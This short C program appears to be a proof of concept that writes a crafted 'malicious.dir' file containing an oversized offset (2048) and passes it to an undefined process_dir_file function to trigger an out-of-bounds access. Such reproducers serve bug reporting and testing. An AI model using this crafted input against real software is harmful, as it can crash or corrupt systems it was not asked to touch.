#include <stdio.h>
#include <stdlib.h>

int main() {
    // Create a malicious .dir file with an invalid offset
    FILE *malicious_file = fopen("malicious.dir", "wb");
    if (!malicious_file) {
        perror("Failed to create malicious file");
        return 1;
    }

    unsigned int invalid_offset = 2048; // Offset larger than buffer
    fwrite(&invalid_offset, sizeof(unsigned int), 1, malicious_file);
    fclose(malicious_file);

    // Now run the vulnerable code
    process_dir_file("malicious.dir");
    return 0;
}
